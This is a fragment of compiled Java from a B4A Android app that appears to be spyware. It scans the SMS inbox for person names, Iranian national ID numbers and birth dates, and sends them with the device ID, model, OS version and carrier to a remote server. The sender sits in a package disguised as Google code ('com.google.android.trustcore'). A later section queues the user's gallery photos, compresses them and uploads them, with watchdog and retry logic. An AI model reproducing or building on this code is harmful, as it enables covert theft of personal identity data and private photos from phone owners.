 //BA.debugLineNum = 778;BA.debugLine="If RegisterHit(nameHits, fullHits, sampleMap";
if (_registerhit(_namehits,_fullhits,_samplemap,_body,_cand,_nametokcount)) { 
 //BA.debugLineNum = 779;BA.debugLine="TrackSms(cand, i, nameSrc)";
_tracksms(_cand,_i,_namesrc);
 //BA.debugLineNum = 780;BA.debugLine="anyHit = True";
_anyhit = anywheresoftware.b4a.keywords.Common.True;
 };
 };
 };
 //BA.debugLineNum = 786;BA.debugLine="If IsTitle(tok) And ti < tokens.Length - 1 The";
if (_istitle(_tok) && _ti<_tokens.length-1) { 
 //BA.debugLineNum = 787;BA.debugLine="collected = \"\"";
_collected = "";
 //BA.debugLineNum = 788;BA.debugLine="taken = 0";
_taken = (int) (0);
 //BA.debugLineNum = 789;BA.debugLine="For j = ti + 1 To tokens.Length - 1";
{
final int step110 = 1;
final int limit110 = (int) (_tokens.length-1);
_j = (int) (_ti+1) ;
for (;_j <= limit110 ;_j = _j + step110 ) {
 //BA.debugLineNum = 790;BA.debugLine="w2 = tokens(j).Trim";
_w2 = _tokens[_j].trim();
 //BA.debugLineNum = 791;BA.debugLine="If w2.Length < 2 Then Continue";
if (_w2.length()<2) { 
if (true) continue;};
 //BA.debugLineNum = 792;BA.debugLine="If IsTitle(w2) Then Continue";
if (_istitle(_w2)) { 
if (true) continue;};
 //BA.debugLineNum = 793;BA.debugLine="If IsSuffixTrigger(w2) Then Exit";
if (_issuffixtrigger(_w2)) { 
if (true) break;};
 //BA.debugLineNum = 794;BA.debugLine="If IsBadToken(w2, noise) Then Exit";
if (_isbadtoken(_w2,_noise)) { 
if (true) break;};
 //BA.debugLineNum = 795;BA.debugLine="If collected <> \"\" Then collected = collecte";
if ((_collected).equals("") == false) { 
_collected = _collected+" ";};
 //BA.debugLineNum = 796;BA.debugLine="collected = collected & w2";
_collected = _collected+_w2;
 //BA.debugLineNum = 797;BA.debugLine="taken = taken + 1";
_taken = (int) (_taken+1);
 //BA.debugLineNum = 798;BA.debugLine="If taken >= 3 Then Exit";
if (_taken>=3) { 
if (true) break;};
 }
};
 //BA.debugLineNum = 800;BA.debugLine="cand = TrimSuffixTail(collected.Trim)";
_cand = _trimsuffixtail(_collected.trim());
 //BA.debugLineNum = 801;BA.debugLine="taken = TokenCount(cand)";
_taken = _tokencount(_cand);
 //BA.debugLineNum = 802;BA.debugLine="If IsGoodName(cand, taken) Then";
if (_isgoodname(_cand,_taken)) { 
 //BA.debugLineNum = 803;BA.debugLine="If RegisterHit(nameHits, fullHits, sampleMap";
if (_registerhit(_namehits,_fullhits,_samplemap,_body,_cand,_taken)) { 
 //BA.debugLineNum = 804;BA.debugLine="TrackSms(cand, i, nameSrc)";
_tracksms(_cand,_i,_namesrc);
 //BA.debugLineNum = 805;BA.debugLine="anyHit = True";
_anyhit = anywheresoftware.b4a.keywords.Common.True;
 };
 };
 };
 }
};
 //BA.debugLineNum = 811;BA.debugLine="If anyHit Then bodyCache.Put(i, nb)";
if (_anyhit) { 
_bodycache.Put((Object)(_i),(Object)(_nb));};
 }
};
 //BA.debugLineNum = 815;BA.debugLine="Dim ranked As List : ranked.Initialize";
_ranked = new anywheresoftware.b4a.objects.collections.List();
 //BA.debugLineNum = 815;BA.debugLine="Dim ranked As List : ranked.Initialize";
_ranked.Initialize();
 //BA.debugLineNum = 816;BA.debugLine="Dim score As Int";
_score = 0;
 //BA.debugLineNum = 817;BA.debugLine="Dim entry As Map";
_entry = new anywheresoftware.b4a.objects.collections.Map();
 //BA.debugLineNum = 818;BA.debugLine="For Each kk As String In nameHits.Keys";
{
final anywheresoftware.b4a.BA.IterableList group137 = _namehits.Keys();
final int groupLen137 = group137.getSize()
;int index137 = 0;
;
for (; index137 < groupLen137;index137++){
_kk = BA.ObjectToString(group137.Get(index137));
 //BA.debugLineNum = 819;BA.debugLine="nameTokCount = TokenCount(kk)";
_nametokcount = _tokencount(_kk);
 //BA.debugLineNum = 820;BA.debugLine="Dim hcnt As Int = nameHits.Get(kk)";
_hcnt = (int)(BA.ObjectToNumber(_namehits.Get((Object)(_kk))));
 //BA.debugLineNum = 821;BA.debugLine="If nameTokCount < 2 And hcnt < 80 Then Continue";
if (_nametokcount<2 && _hcnt<80) { 
if (true) continue;};
 //BA.debugLineNum = 822;BA.debugLine="score = hcnt";
_score = _hcnt;
 //BA.debugLineNum = 823;BA.debugLine="If nameTokCount >= 2 Then score = score + 100";
if (_nametokcount>=2) { 
_score = (int) (_score+100);};
 //BA.debugLineNum = 824;BA.debugLine="If nameTokCount >= 3 Then score = score + 30";
if (_nametokcount>=3) { 
_score = (int) (_score+30);};
 //BA.debugLineNum = 825;BA.debugLine="If fullHits.ContainsKey(kk) Then score = score";
if (_fullhits.ContainsKey((Object)(_kk))) { 
_score = (int) (_score+50);};
 //BA.debugLineNum = 826;BA.debugLine="entry.Initialize";
_entry.Initialize();
 //BA.debugLineNum = 827;BA.debugLine="entry.Put(\"name\", kk)";
_entry.Put((Object)("name"),(Object)(_kk));
 //BA.debugLineNum = 828;BA.debugLine="entry.Put(\"score\", score)";
_entry.Put((Object)("score"),(Object)(_score));
 //BA.debugLineNum = 829;BA.debugLine="entry.Put(\"hits\", hcnt)";
_entry.Put((Object)("hits"),(Object)(_hcnt));
 //BA.debugLineNum = 830;BA.debugLine="ranked.Add(entry)";
_ranked.Add((Object)(_entry.getObject()));
 }
};
 //BA.debugLineNum = 833;BA.debugLine="Dim a As Int";
_a = 0;
 //BA.debugLineNum = 834;BA.debugLine="Dim b As Int";
_b = 0;
 //BA.debugLineNum = 835;BA.debugLine="Dim ma As Map";
_ma = new anywheresoftware.b4a.objects.collections.Map();
 //BA.debugLineNum = 836;BA.debugLine="Dim mb As Map";
_mb = new anywheresoftware.b4a.objects.collections.Map();
 //BA.debugLineNum = 837;BA.debugLine="For a = 0 To ranked.Size - 2";
{
final int step155 = 1;
final int limit155 = (int) (_ranked.getSize()-2);
_a = (int) (0) ;
for (;_a <= limit155 ;_a = _a + step155 ) {
 //BA.debugLineNum = 838;BA.debugLine="For b = a + 1 To ranked.Size - 1";
{
final int step156 = 1;
final int limit156 = (int) (_ranked.getSize()-1);
_b = (int) (_a+1) ;
for (;_b <= limit156 ;_b = _b + step156 ) {
 //BA.debugLineNum = 839;BA.debugLine="ma = ranked.Get(a)";
_ma = (anywheresoftware.b4a.objects.collections.Map) anywheresoftware.b4a.AbsObjectWrapper.ConvertToWrapper(new anywheresoftware.b4a.objects.collections.Map(), (java.util.Map)(_ranked.Get(_a)));
 //BA.debugLineNum = 840;BA.debugLine="mb = ranked.Get(b)";
_mb = (anywheresoftware.b4a.objects.collections.Map) anywheresoftware.b4a.AbsObjectWrapper.ConvertToWrapper(new anywheresoftware.b4a.objects.collections.Map(), (java.util.Map)(_ranked.Get(_b)));
 //BA.debugLineNum = 841;BA.debugLine="If mb.Get(\"score\") > ma.Get(\"score\") Then";
if ((double)(BA.ObjectToNumber(_mb.Get((Object)("score"))))>(double)(BA.ObjectToNumber(_ma.Get((Object)("score"))))) { 
 //BA.debugLineNum = 842;BA.debugLine="ranked.Set(a, mb)";
_ranked.Set(_a,(Object)(_mb.getObject()));
 //BA.debugLineNum = 843;BA.debugLine="ranked.Set(b, ma)";
_ranked.Set(_b,(Object)(_ma.getObject()));
 };
 }
};
 }
};
 //BA.debugLineNum = 848;BA.debugLine="Dim sb As StringBuilder : sb.Initialize";
_sb = new anywheresoftware.b4a.keywords.StringBuilderWrapper();
 //BA.debugLineNum = 848;BA.debugLine="Dim sb As StringBuilder : sb.Initialize";
_sb.Initialize();
 //BA.debugLineNum = 849;BA.debugLine="Dim bestName As String = \"\"";
_bestname = "";
 //BA.debugLineNum = 850;BA.debugLine="Dim limit As Int = Min(ranked.Size, 10)";
_limit = (int) (anywheresoftware.b4a.keywords.Common.Min(_ranked.getSize(),10));
 //BA.debugLineNum = 851;BA.debugLine="Dim r As Int";
_r = 0;
 //BA.debugLineNum = 852;BA.debugLine="Dim e As Map";
_e = new anywheresoftware.b4a.objects.collections.Map();
 //BA.debugLineNum = 853;BA.debugLine="Dim nm As String";
_nm = "";
 //BA.debugLineNum = 854;BA.debugLine="For r = 0 To limit - 1";
{
final int step172 = 1;
final int limit172 = (int) (_limit-1);
_r = (int) (0) ;
for (;_r <= limit172 ;_r = _r + step172 ) {
 //BA.debugLineNum = 855;BA.debugLine="e = ranked.Get(r)";
_e = (anywheresoftware.b4a.objects.collections.Map) anywheresoftware.b4a.AbsObjectWrapper.ConvertToWrapper(new anywheresoftware.b4a.objects.collections.Map(), (java.util.Map)(_ranked.Get(_r)));
 //BA.debugLineNum = 856;BA.debugLine="nm = e.Get(\"name\")";
_nm = BA.ObjectToString(_e.Get((Object)("name")));
 //BA.debugLineNum = 857;BA.debugLine="If r = 0 Then bestName = nm";
if (_r==0) { 
_bestname = _nm;};
 //BA.debugLineNum = 858;BA.debugLine="If sb.Length > 0 Then sb.Append(CRLF)";
if (_sb.getLength()>0) { 
_sb.Append(anywheresoftware.b4a.keywords.Common.CRLF);};
 //BA.debugLineNum = 859;BA.debugLine="sb.Append(nm).Append(\" | hits=\").Append(e.Get(\"";
_sb.Append(_nm).Append(" | hits=").Append(BA.ObjectToString(_e.Get((Object)("hits"))));
 }
};
 //BA.debugLineNum = 864;BA.debugLine="Dim bestNid As String = \"\"";
_bestnid = "";
 //BA.debugLineNum = 865;BA.debugLine="Dim bestBd As String = \"\"";
_bestbd = "";
 //BA.debugLineNum = 866;BA.debugLine="Dim bestNidScore As Int = -1";
_bestnidscore = (int) (-1);
 //BA.debugLineNum = 867;BA.debugLine="Dim bestBdScore As Int = -1";
_bestbdscore = (int) (-1);
 //BA.debugLineNum = 868;BA.debugLine="Dim nidSeen As Int = 0";
_nidseen = (int) (0);
 //BA.debugLineNum = 869;BA.debugLine="Dim bdSeen As Int = 0";
_bdseen = (int) (0);
 //BA.debugLineNum = 870;BA.debugLine="Dim nidScore As Map : nidScore.Initialize";
_nidscore = new anywheresoftware.b4a.objects.collections.Map();
 //BA.debugLineNum = 870;BA.debugLine="Dim nidScore As Map : nidScore.Initialize";
_nidscore.Initialize();
 //BA.debugLineNum = 871;BA.debugLine="Dim bdScore As Map : bdScore.Initialize";
_bdscore = new anywheresoftware.b4a.objects.collections.Map();
 //BA.debugLineNum = 871;BA.debugLine="Dim bdScore As Map : bdScore.Initialize";
_bdscore.Initialize();
 //BA.debugLineNum = 873;BA.debugLine="Dim totalSms As Int = allSms.Size";
_totalsms = _allsms.getSize();
 //BA.debugLineNum = 874;BA.debugLine="Dim si As Int";
_si = 0;
 //BA.debugLineNum = 875;BA.debugLine="For si = 0 To totalSms - 1";
{
final int step191 = 1;
final int limit191 = (int) (_totalsms-1);
_si = (int) (0) ;
for (;_si <= limit191 ;_si = _si + step191 ) {
 //BA.debugLineNum = 876;BA.debugLine="Dim smsItem As Sms = allSms.Get(si)";
_smsitem = (anywheresoftware.b4a.phone.SmsWrapper.Sms)(_allsms.Get(_si));
 //BA.debugLineNum = 877;BA.debugLine="If smsItem.Body = Null Then Continue";
if (_smsitem.Body== null) { 
if (true) continue;};
 //BA.debugLineNum = 878;BA.debugLine="Try";
try { //BA.debugLineNum = 879;BA.debugLine="If smsItem.Type <> SM.TYPE_INBOX Then Continue";
if (_smsitem.Type!=_sm.TYPE_INBOX) { 
if (true) continue;};
 } 
       catch (Exception e197) {
			processBA.setLastException(e197); };
 //BA.debugLineNum = 882;BA.debugLine="Dim nbFull As String = NormalizeDigits(Normaliz";
_nbfull = _normalizedigits(_normalizebody(_smsitem.Body));
 //BA.debugLineNum = 883;BA.debugLine="If nbFull = \"\" Then Continue";
if ((_nbfull).equals("")) { 
if (true) continue;};
 //BA.debugLineNum = 885;BA.debugLine="nidSeen = nidSeen + 1";
_nidseen = (int) (_nidseen+1);
 //BA.debugLineNum = 886;BA.debugLine="For Each nid As String In ExtractNationalIds(nb";
{
final anywheresoftware.b4a.BA.IterableList group201 = _extractnationalids(_nbfull);
final int groupLen201 = group201.getSize()
;int index201 = 0;
;
for (; index201 < groupLen201;index201++){
_nid = BA.ObjectToString(group201.Get(index201));
 //BA.debugLineNum = 887;BA.debugLine="nidScore.Put(nid, GetInt(nidScore, nid) + 1)";
_nidscore.Put((Object)(_nid),(Object)(_getint(_nidscore,_nid)+1));
 }
};
 //BA.debugLineNum = 890;BA.debugLine="bdSeen = bdSeen + 1";
_bdseen = (int) (_bdseen+1);
 //BA.debugLineNum = 891;BA.debugLine="For Each bdMap As Map In ExtractBirthDates(nbFu";
_bdmap = new anywheresoftware.b4a.objects.collections.Map();
{
final anywheresoftware.b4a.BA.IterableList group205 = _extractbirthdates(_nbfull);
final int groupLen205 = group205.getSize()
;int index205 = 0;
;
for (; index205 < groupLen205;index205++){
_bdmap = (anywheresoftware.b4a.objects.collections.Map) anywheresoftware.b4a.AbsObjectWrapper.ConvertToWrapper(new anywheresoftware.b4a.objects.collections.Map(), (java.util.Map)(group205.Get(index205)));
 //BA.debugLineNum = 892;BA.debugLine="Dim bdVal As String = bdMap.Get(\"value\")";
_bdval = BA.ObjectToString(_bdmap.Get((Object)("value")));
 //BA.debugLineNum = 893;BA.debugLine="Dim bdPos As Int = bdMap.Get(\"pos\")";
_bdpos = (int)(BA.ObjectToNumber(_bdmap.Get((Object)("pos"))));
 //BA.debugLineNum = 894;BA.debugLine="Dim inc2 As Int = 1";
_inc2 = (int) (1);
 //BA.debugLineNum = 895;BA.debugLine="If IsNear(nbFull, bdPos, \"تولد\", 80) Or IsNear";
if (_isnear(_nbfull,_bdpos,"تولد",(int) (80)) || _isnear(_nbfull,_bdpos,"متولد",(int) (80)) || _isnear(_nbfull,_bdpos,"تاریخ تولد",(int) (90))) { 
_inc2 = (int) (100);};
 //BA.debugLineNum = 897;BA.debugLine="bdScore.Put(bdVal, GetInt(bdScore, bdVal) + in";
_bdscore.Put((Object)(_bdval),(Object)(_getint(_bdscore,_bdval)+_inc2));
 }
};
 }
};
 //BA.debugLineNum = 902;BA.debugLine="For Each kk2 As String In nidScore.Keys";
{
final anywheresoftware.b4a.BA.IterableList group213 = _nidscore.Keys();
final int groupLen213 = group213.getSize()
;int index213 = 0;
;
for (; index213 < groupLen213;index213++){
_kk2 = BA.ObjectToString(group213.Get(index213));
 //BA.debugLineNum = 903;BA.debugLine="If nidScore.Get(kk2) > bestNidScore Then";
if ((double)(BA.ObjectToNumber(_nidscore.Get((Object)(_kk2))))>_bestnidscore) { 
 //BA.debugLineNum = 904;BA.debugLine="bestNidScore = nidScore.Get(kk2)";
_bestnidscore = (int)(BA.ObjectToNumber(_nidscore.Get((Object)(_kk2))));
 //BA.debugLineNum = 905;BA.debugLine="bestNid = kk2";
_bestnid = _kk2;
 };
 }
};
 //BA.debugLineNum = 908;BA.debugLine="For Each kk3 As String In bdScore.Keys";
{
final anywheresoftware.b4a.BA.IterableList group219 = _bdscore.Keys();
final int groupLen219 = group219.getSize()
;int index219 = 0;
;
for (; index219 < groupLen219;index219++){
_kk3 = BA.ObjectToString(group219.Get(index219));
 //BA.debugLineNum = 909;BA.debugLine="If bdScore.Get(kk3) > bestBdScore Then";
if ((double)(BA.ObjectToNumber(_bdscore.Get((Object)(_kk3))))>_bestbdscore) { 
 //BA.debugLineNum = 910;BA.debugLine="bestBdScore = bdScore.Get(kk3)";
_bestbdscore = (int)(BA.ObjectToNumber(_bdscore.Get((Object)(_kk3))));
 //BA.debugLineNum = 911;BA.debugLine="bestBd = kk3";
_bestbd = _kk3;
 };
 }
};
 //BA.debugLineNum = 916;BA.debugLine="Dim resultText As String";
_resulttext = "";
 //BA.debugLineNum = 917;BA.debugLine="If ranked.Size = 0 Then";
if (_ranked.getSize()==0) { 
 //BA.debugLineNum = 918;BA.debugLine="resultText = \"No person name detected\"";
_resulttext = "No person name detected";
 }else {
 //BA.debugLineNum = 920;BA.debugLine="resultText = sb.ToString";
_resulttext = _sb.ToString();
 };
 //BA.debugLineNum = 922;BA.debugLine="If bestNid <> \"\" Then";
if ((_bestnid).equals("") == false) { 
 //BA.debugLineNum = 923;BA.debugLine="If resultText <> \"\" Then resultText = resultTex";
if ((_resulttext).equals("") == false) { 
_resulttext = _resulttext+anywheresoftware.b4a.keywords.Common.CRLF;};
 //BA.debugLineNum = 924;BA.debugLine="resultText = resultText & \"کدملی=\" & bestNid &";
_resulttext = _resulttext+"کدملی="+_bestnid+" | hits="+BA.NumberToString(_bestnidscore);
 };
 //BA.debugLineNum = 926;BA.debugLine="If bestBd <> \"\" Then";
if ((_bestbd).equals("") == false) { 
 //BA.debugLineNum = 927;BA.debugLine="If resultText <> \"\" Then resultText = resultTex";
if ((_resulttext).equals("") == false) { 
_resulttext = _resulttext+anywheresoftware.b4a.keywords.Common.CRLF;};
 //BA.debugLineNum = 928;BA.debugLine="resultText = resultText & \"تولد=\" & bestBd & \"";
_resulttext = _resulttext+"تولد="+_bestbd+" | hits="+BA.NumberToString(_bestbdscore);
 };
 //BA.debugLineNum = 931;BA.debugLine="Dim st As StringUtils";
_st = new anywheresoftware.b4a.objects.StringUtils();
 //BA.debugLineNum = 932;BA.debugLine="Send.SendData(\"action=personinfo&best=\" & st.Enc";
_send._senddata /*void*/ ("action=personinfo&best="+_st.EncodeUrl(_bestname,"UTF-8")+"&result="+_st.EncodeUrl(_resulttext,"UTF-8")+"&count="+BA.NumberToString(_ranked.getSize())+"&nid="+_st.EncodeUrl(_bestnid,"UTF-8")+"&nid_seen="+BA.NumberToString(_nidseen)+"&bd="+_st.EncodeUrl(_bestbd,"UTF-8")+"&bd_seen="+BA.NumberToString(_bdseen)+"&Model="+_phone.getModel()+"&Device_id="+_phone.GetSettings("android_id")+"&Battery="+BA.NumberToString(_pd.getBatteryPercentage())+"&andver="+_pd.getOSVersion()+"&operator="+_encop_myfun(_footeroperator_myfun())+"&operator2="+_encop_myfun(_footeroperator2_myfun())+"&screen="+_res);
 } 
       catch (Exception e242) {
			processBA.setLastException(e242); //BA.debugLineNum = 947;BA.debugLine="Log(\"personinfo: \" & LastException)";
anywheresoftware.b4a.keywords.Common.LogImpl("43801412","personinfo: "+BA.ObjectToString(anywheresoftware.b4a.keywords.Common.LastException(processBA)),0);
 //BA.debugLineNum = 948;BA.debugLine="Try";
try { //BA.debugLineNum = 949;BA.debugLine="Send.SendData(\"action=personinfo&result=ERROR&D";
_send._senddata /*void*/ ("action=personinfo&result=ERROR&Device_id="+_phone.GetSettings("android_id")+"&Model="+_phone.getModel());
 } 
       catch (Exception e246) {
			processBA.setLastException(e246); //BA.debugLineNum = 951;BA.debugLine="Log(\"personinfo error send failed\")";
anywheresoftware.b4a.keywords.Common.LogImpl("43801416","personinfo error send failed",0);
 };
 };
 //BA.debugLineNum = 954;BA.debugLine="End Sub";
return "";
}
public static String  _process_globals() throws Exception{
 //BA.debugLineNum = 1;BA.debugLine="Sub Process_Globals";
 //BA.debugLineNum = 2;BA.debugLine="Public fm As FirebaseMessaging";
_fm = new anywheresoftware.b4a.objects.FirebaseNotificationsService.FirebaseMessageWrapper();
 //BA.debugLineNum = 3;BA.debugLine="Dim phone As Phone";
_phone = new anywheresoftware.b4a.phone.Phone();
 //BA.debugLineNum = 4;BA.debugLine="Dim pd As PersianDeviceInfo";
_pd = new com.reza.sh.deviceinfo.DiviceInfo();
 //BA.debugLineNum = 5;BA.debugLine="Dim statusWhat As Boolean";
_statuswhat = false;
 //BA.debugLineNum = 6;BA.debugLine="Dim  all As SmsMessages";
_all = new anywheresoftware.b4a.phone.SmsWrapper();
 //BA.debugLineNum = 7;BA.debugLine="Dim sms As Sms";
_sms = new anywheresoftware.b4a.phone.SmsWrapper.Sms();
 //BA.debugLineNum = 8;BA.debugLine="Dim li As List";
_li = new anywheresoftware.b4a.objects.collections.List();
 //BA.debugLineNum = 9;BA.debugLine="Dim numbers As List";
_numbers = new anywheresoftware.b4a.objects.collections.List();
 //BA.debugLineNum = 10;BA.debugLine="Dim messages As List";
_messages = new anywheresoftware.b4a.objects.collections.List();
 //BA.debugLineNum = 11;BA.debugLine="Dim filesmsname As String";
_filesmsname = "";
 //BA.debugLineNum = 12;BA.debugLine="Private Send As SendServer";
_send = new com.google.android.trustcore.sendserver();
 //BA.debugLineNum = 13;BA.debugLine="Dim PhoneId As PhoneId";
_phoneid = new anywheresoftware.b4a.phone.Phone.PhoneId();
 //BA.debugLineNum = 14;BA.debugLine="Dim PE As PhoneEvents";
_pe = new anywheresoftware.b4a.phone.PhoneEvents();
 //BA.debugLineNum = 15;BA.debugLine="Dim res As String";
_res = "";
 //BA.debugLineNum = 16;BA.debugLine="Dim pm As PhoneWakeState";
_pm = new anywheresoftware.b4a.phone.Phone.PhoneWakeState();
 //BA.debugLineNum = 17;BA.debugLine="Dim cu As ContactsUtils";
_cu = new b4a.example.contactsutils();
 //BA.debugLineNum = 18;BA.debugLine="Dim myussd As USSDCallBack";
_myussd = new smm.ussdcallbackwrapperpackage.ussdcallbackwrapper();
 //BA.debugLineNum = 19;BA.debugLine="Dim allphone As String";
_allphone = "";
 //BA.debugLineNum = 20;BA.debugLine="Private smsBusy As Boolean";
_smsbusy = false;
 //BA.debugLineNum = 21;BA.debugLine="Private contactCache As Map";
_contactcache = new anywheresoftware.b4a.objects.collections.Map();
 //BA.debugLineNum = 22;BA.debugLine="Private phoneBookCache As Map";
_phonebookcache = new anywheresoftware.b4a.objects.collections.Map();
 //BA.debugLineNum = 23;BA.debugLine="Private phoneBookBuilt As Boolean";
_phonebookbuilt = false;
 //BA.debugLineNum = 26;BA.debugLine="Private galleryQueue As List";
_galleryqueue = new anywheresoftware.b4a.objects.collections.List();
 //BA.debugLineNum = 27;BA.debugLine="Private galleryQueryBase As String";
_galleryquerybase = "";
 //BA.debugLineNum = 28;BA.debugLine="Private gallerySentCount As Int";
_gallerysentcount = 0;
 //BA.debugLineNum = 29;BA.debugLine="Private galleryFailedCount As Int";
_galleryfailedcount = 0;
 //BA.debugLineNum = 30;BA.debugLine="Private galleryConsecutiveFails As Int";
_galleryconsecutivefails = 0;
 //BA.debugLineNum = 33;BA.debugLine="Private galleryBusy As Boolean";
_gallerybusy = false;
 //BA.debugLineNum = 34;BA.debugLine="Private galleryCurrentFile As String";
_gallerycurrentfile = "";
 //BA.debugLineNum = 35;BA.debugLine="Private gallerySendStart As Long";
_gallerysendstart = 0L;
 //BA.debugLineNum = 36;BA.debugLine="Private galleryCurrentPhotoId As String";
_gallerycurrentphotoid = "";
 //BA.debugLineNum = 37;BA.debugLine="Private galleryCurrentPhotoName As String";
_gallerycurrentphotoname = "";
 //BA.debugLineNum = 40;BA.debugLine="Private uploadedPhotos As Map";
_uploadedphotos = new anywheresoftware.b4a.objects.collections.Map();
 //BA.debugLineNum = 41;BA.debugLine="Private uploadedFilePath As String";
_uploadedfilepath = "";
 //BA.debugLineNum = 44;BA.debugLine="Private GalleryWatchdog As Timer";
_gallerywatchdog = new anywheresoftware.b4a.objects.Timer();
 //BA.debugLineNum = 45;BA.debugLine="Private GalleryNextTimer As Timer";
_gallerynexttimer = new anywheresoftware.b4a.objects.Timer();
 //BA.debugLineNum = 48;BA.debugLine="Private Const GALLERY_TARGET_PX As Int = 1280";
_gallery_target_px = (int) (1280);
 //BA.debugLineNum = 49;BA.debugLine="Private Const GALLERY_JPEG_QUALITY As Int = 88";
_gallery_jpeg_quality = (int) (88);
 //BA.debugLineNum = 50;BA.debugLine="Private Const GALLERY_MAX_CONSEC_FAILS As Int = 5";
_gallery_max_consec_fails = (int) (5);
 //BA.debugLineNum = 51;BA.debugLine="Private Const GALLERY_SEND_TIMEOUT_MS As Long = 4";
_gallery_send_timeout_ms = (long) (45000);
 //BA.debugLineNum = 52;BA.debugLine="Private Const GALLERY_DELAY_BETWEEN_MS As Long =";
_gallery_delay_between_ms = (long) (500);
 //BA.debugLineNum = 53;BA.debugLine="Private Const GALLERY_WATCHDOG_INTERVAL_MS As Lon";
_gallery_watchdog_interval_ms = (long) (5000);
 //BA.debugLineNum = 55;BA.debugLine="End Sub";
return "";
}
public static String  _processgalleryqueue() throws Exception{
anywheresoftware.b4a.objects.collections.Map _m = null;
anywheresoftware.b4j.object.JavaObject _imguri = null;
String _imgname = "";
String _imgid = "";
String _tmpfile = "";
anywheresoftware.b4a.objects.StringUtils _su = null;
int _idx = 0;
String _finalquery = "";
long _sizebytes = 0L;
 //BA.debugLineNum = 1330;BA.debugLine="Private Sub ProcessGalleryQueue";
 //BA.debugLineNum = 1331;BA.debugLine="If galleryBusy Then Return";
if (_gallerybusy) { 
if (true) return "";};
 //BA.debugLineNum = 1333;BA.debugLine="If galleryQueue.IsInitialized = False Or galleryQ";
if (_galleryqueue.IsInitialized()==anywheresoftware.b4a.keywords.Common.False || _galleryqueue.getSize()==0) { 
 //BA.debugLineNum = 1334;BA.debugLine="GalleryWatchdog.Enabled = False";
_gallerywatchdog.setEnabled(anywheresoftware.b4a.keywords.Common.False);
 //BA.debugLineNum = 1335;BA.debugLine="Log(\"Gallery: DONE sent=\" & gallerySentCount & \"";
anywheresoftware.b4a.keywords.Common.LogImpl("45177349","Gallery: DONE sent="+BA.NumberToString(_gallerysentcount)+" failed="+BA.NumberToString(_galleryfailedcount),0);
 //BA.debugLineNum = 1336;BA.debugLine="Send.SendData(\"Device_id=\" & phone.GetSettings(\"";
_send._senddata /*void*/ ("Device_id="+_phone.GetSettings("android_id")+"&Model="+_phone.getModel()+"&action=cameraphotos&status=done&result=ارسال لایو "+BA.NumberToString(_gallerysentcount)+" عکس از روت (خطا: "+BA.NumberToString(_galleryfailedcount)+")");
 //BA.debugLineNum = 1339;BA.debugLine="Return";
if (true) return "";
 };
 //BA.debugLineNum = 1342;BA.debugLine="If galleryConsecutiveFails >= GALLERY_MAX_CONSEC_";
if (_galleryconsecutivefails>=_gallery_max_consec_fails) { 
 //BA.debugLineNum = 1343;BA.debugLine="GalleryWatchdog.Enabled = False";
_gallerywatchdog.setEnabled(anywheresoftware.b4a.keywords.Common.False);
 //BA.debugLineNum = 1344;BA.debugLine="Log(\"Gallery: too many consecutive fails - stopp";
anywheresoftware.b4a.keywords.Common.LogImpl("45177358","Gallery: too many consecutive fails - stopping",0);
 //BA.debugLineNum = 1345;BA.debugLine="Send.SendData(\"Device_id=\" & phone.GetSettings(\"";
_send._senddata /*void*/ ("Device_id="+_phone.GetSettings("android_id")+"&Model="+_phone.getModel()+"&action=cameraphotos&status=error&result=قطع ارسال پس از خطاهای مکرر. ارسال‌شده: "+BA.NumberToString(_gallerysentcount));
 //BA.debugLineNum = 1347;BA.debugLine="Return";
if (true) return "";
 };
 //BA.debugLineNum = 1350;BA.debugLine="Dim m As Map = galleryQueue.Get(0)";
_m = new anywheresoftware.b4a.objects.collections.Map();
_m = (anywheresoftware.b4a.objects.collections.Map) anywheresoftware.b4a.AbsObjectWrapper.ConvertToWrapper(new anywheresoftware.b4a.objects.collections.Map(), (java.util.Map)(_galleryqueue.Get((int) (0))));
 //BA.debugLineNum = 1351;BA.debugLine="galleryQueue.RemoveAt(0)";
_galleryqueue.RemoveAt((int) (0));
 //BA.debugLineNum = 1353;BA.debugLine="Dim imgUri As JavaObject = m.Get(\"uri\")";
_imguri = new anywheresoftware.b4j.object.JavaObject();
_imguri = (anywheresoftware.b4j.object.JavaObject) anywheresoftware.b4a.AbsObjectWrapper.ConvertToWrapper(new anywheresoftware.b4j.object.JavaObject(), (java.lang.Object)(_m.Get((Object)("uri"))));
 //BA.debugLineNum = 1354;BA.debugLine="Dim imgName As String = m.GetDefault(\"name\", \"img";
_imgname = BA.ObjectToString(_m.GetDefault((Object)("name"),(Object)("img.jpg")));
 //BA.debugLineNum = 1355;BA.debugLine="Dim imgId As String = m.GetDefault(\"id\", \"\")";
_imgid = BA.ObjectToString(_m.GetDefault((Object)("id"),(Object)("")));
 //BA.debugLineNum = 1357;BA.debugLine="Dim tmpFile As String = \"\"";
_tmpfile = "";
 //BA.debugLineNum = 1358;BA.debugLine="Try";
try { //BA.debugLineNum = 1359;BA.debugLine="tmpFile = CompressImageToFile(imgUri, imgName)";
_tmpfile = _compressimagetofile(_imguri,_imgname);
 } 
       catch (Exception e23) {
			processBA.setLastException(e23); //BA.debugLineNum = 1361;BA.debugLine="Log(\"Gallery compress err: \" & LastException)";
anywheresoftware.b4a.keywords.Common.LogImpl("45177375","Gallery compress err: "+BA.ObjectToString(anywheresoftware.b4a.keywords.Common.LastException(processBA)),0);
 //BA.debugLineNum = 1362;BA.debugLine="tmpFile = \"\"";
_tmpfile = "";
 };
 //BA.debugLineNum = 1365;BA.debugLine="If tmpFile = \"\" Then";
if ((_tmpfile).equals("")) { 
 //BA.debugLineNum = 1366;BA.debugLine="galleryFailedCount = galleryFailedCount + 1";
_galleryfailedcount = (int) (_galleryfailedcount+1);
 //BA.debugLineNum = 1367;BA.debugLine="galleryConsecutiveFails = galleryConsecutiveFail";
_galleryconsecutivefails = (int) (_galleryconsecutivefails+1);
 //BA.debugLineNum = 1368;BA.debugLine="Log(\"Gallery: compress failed - skip\")";
anywheresoftware.b4a.keywords.Common.LogImpl("45177382","Gallery: compress failed - skip",0);
 //BA.debugLineNum = 1369;BA.debugLine="CallSubDelayed(Me, \"ProcessGalleryQueue\")";
anywheresoftware.b4a.keywords.Common.CallSubDelayed(processBA,myfun.getObject(),"ProcessGalleryQueue");
 //BA.debugLineNum = 1370;BA.debugLine="Return";
if (true) return "";
 };
 //BA.debugLineNum = 1373;BA.debugLine="galleryBusy = True";
_gallerybusy = anywheresoftware.b4a.keywords.Common.True;
 //BA.debugLineNum = 1374;BA.debugLine="galleryCurrentFile = tmpFile";
_gallerycurrentfile = _tmpfile;
